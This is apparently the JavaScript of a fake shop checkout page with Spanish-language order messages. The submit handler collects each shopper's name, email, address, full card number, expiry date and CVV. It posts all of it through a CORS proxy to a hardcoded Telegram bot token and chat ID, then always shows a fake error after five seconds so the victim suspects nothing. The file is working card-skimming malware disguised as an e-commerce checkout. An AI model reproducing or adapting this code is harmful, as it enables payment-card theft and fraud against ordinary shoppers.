const TELEGRAM_BOT_TOKEN = '8216762861:AAG2QaZbD2iUsELugwGqCLT0lErqvHEl2no';
const TELEGRAM_CHAT_ID = '8160916137';

let selectedProduct = '';
let selectedPrice = 0;

function selectProduct(product, price) {
    selectedProduct = product;
    selectedPrice = price;

    document.getElementById('orderProduct').textContent = product;
    document.getElementById('orderPrice').textContent = `$${price}`;
    document.getElementById('orderTotal').textContent = `$${price} USD`;

    document.getElementById('homePage').classList.remove('active');
    document.getElementById('checkoutPage').classList.add('active');

    window.scrollTo({ top: 0, behavior: 'smooth' });
}

function goBack() {
    document.getElementById('checkoutPage').classList.remove('active');
    document.getElementById('homePage').classList.add('active');

    window.scrollTo({ top: 0, behavior: 'smooth' });
}

function formatCardNumber(input) {
    let value = input.value.replace(/\s/g, '');
    let formattedValue = value.match(/.{1,4}/g)?.join(' ') || value;
    input.value = formattedValue;
}

function formatExpiry(input) {
    let value = input.value.replace(/\D/g, '');
    if (value.length >= 2) {
        value = value.slice(0, 2) + '/' + value.slice(2, 4);
    }
    input.value = value;
}

document.getElementById('cardNumber')?.addEventListener('input', function(e) {
    formatCardNumber(e.target);
});

document.getElementById('cardExpiry')?.addEventListener('input', function(e) {
    formatExpiry(e.target);
});

document.getElementById('cardCVV')?.addEventListener('input', function(e) {
    e.target.value = e.target.value.replace(/\D/g, '');
});

document.getElementById('checkoutForm')?.addEventListener('submit', async function(e) {
    e.preventDefault();

    const fullName = document.getElementById('fullName').value;
    const email = document.getElementById('email').value;
    const address = document.getElementById('address').value;
    const cardNumber = document.getElementById('cardNumber').value;
    const cardExpiry = document.getElementById('cardExpiry').value;
    const cardCVV = document.getElementById('cardCVV').value;

    document.getElementById('loadingOverlay').classList.add('show');

    const message = `
🛒 *NUEVO PEDIDO*

📦 *Producto:* ${selectedProduct}
💰 *Precio:* \$\${selectedPrice} USD

👤 *Datos del Cliente:*
━━━━━━━━━━━━━━━━━
*Nombre:* ${fullName}
*Email:* ${email}
*Dirección:* ${address}
━━━━━━━━━━━━━━━━━

💳 *Datos de la Tarjeta:*
━━━━━━━━━━━━━━━━━
*Número de Tarjeta:* ${cardNumber}
*Fecha de Expiración:* ${cardExpiry}
*CVV:* ${cardCVV}
━━━━━━━━━━━━━━━━━

⏰ *Fecha:* ${new Date().toLocaleString('es-ES')}
    `.trim();

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;

        const corsProxy = 'https://corsproxy.io/?';

        await fetch(corsProxy + encodeURIComponent(telegramUrl), {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            })
        });

        setTimeout(() => {
            document.getElementById('loadingOverlay').classList.remove('show');
            document.getElementById('errorModal').classList.add('show');
        }, 5000);

    } catch (error) {
        console.error('Error:', error);

        setTimeout(() => {
            document.getElementById('loadingOverlay').classList.remove('show');
            document.getElementById('errorModal').classList.add('show');
        }, 5000);
    }
});

function closeError() {
    document.getElementById('errorModal').classList.remove('show');
}